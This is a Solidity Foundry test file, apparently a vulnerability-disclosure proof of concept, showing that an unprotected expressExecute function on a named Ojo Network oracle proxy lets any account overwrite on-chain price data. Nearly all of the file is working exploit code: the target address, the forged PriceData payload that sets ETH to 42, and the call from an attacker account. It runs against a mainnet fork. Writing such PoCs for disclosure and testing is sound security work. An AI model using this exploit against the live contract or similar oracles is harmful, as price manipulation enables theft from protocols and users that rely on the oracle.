// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console} from "forge-std/Test.sol";

/// @title Ojo Network expressExecute Oracle Manipulation PoC
/// @notice Demonstrates that anyone can manipulate Ojo's on-chain price data
///         via the unprotected expressExecute function (Axelar SDK v5.x pattern)
/// @dev Run with: forge test --fork-url https://ethereum-rpc.publicnode.com -vvv

interface IOjoExpress {
    function expressExecute(
        bytes32 commandId,
        string calldata sourceChain,
        string calldata sourceAddress,
        bytes calldata payload
    ) external payable;
}

struct MedianData {
    uint256[] blockNums;
    uint256[] medians;
    uint256[] deviations;
}

struct PriceData {
    bytes32 assetName;
    uint128 price;
    uint64 resolveTime;
    MedianData medianData;
}

contract OjoExpressPoC is Test {
    address constant OJO_PROXY = 0x5BB3E85f91D08fe92a3D123EE35050b763D6E6A7;
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.createSelectFork("https://ethereum-rpc.publicnode.com");
    }

    /// @notice PoC: Manipulate ETH price from ~$3,474 to arbitrary value
    function test_oracle_price_manipulation() public {
        bytes32 ethAsset = bytes32("ETH");

        // 1. Read price BEFORE
        (, bytes memory before) = OJO_PROXY.staticcall(
            abi.encodeWithSignature("getPriceData(bytes32)", ethAsset)
        );

        // 2. Attack: set price to 42
        PriceData[] memory fake = new PriceData[](1);
        fake[0] = PriceData({
            assetName: ethAsset,
            price: 42,
            resolveTime: uint64(block.timestamp),
            medianData: MedianData(new uint256[](0), new uint256[](0), new uint256[](0))
        });

        bytes memory payload = abi.encode(fake, new bytes32[](0), address(0), bytes4(0), bytes(""));
        bytes32 cmdId = keccak256(abi.encodePacked("poc", block.number));

        vm.prank(attacker);
        (bool ok,) = OJO_PROXY.call(
            abi.encodeWithSelector(IOjoExpress.expressExecute.selector, cmdId, "fake", "fake", payload)
        );
        assertTrue(ok, "expressExecute should succeed");

        // 3. Read price AFTER
        (, bytes memory after_) = OJO_PROXY.staticcall(
            abi.encodeWithSignature("getPriceData(bytes32)", ethAsset)
        );

        // 4. Verify manipulation
        assertTrue(keccak256(before) != keccak256(after_), "Price data must change");
    }
}
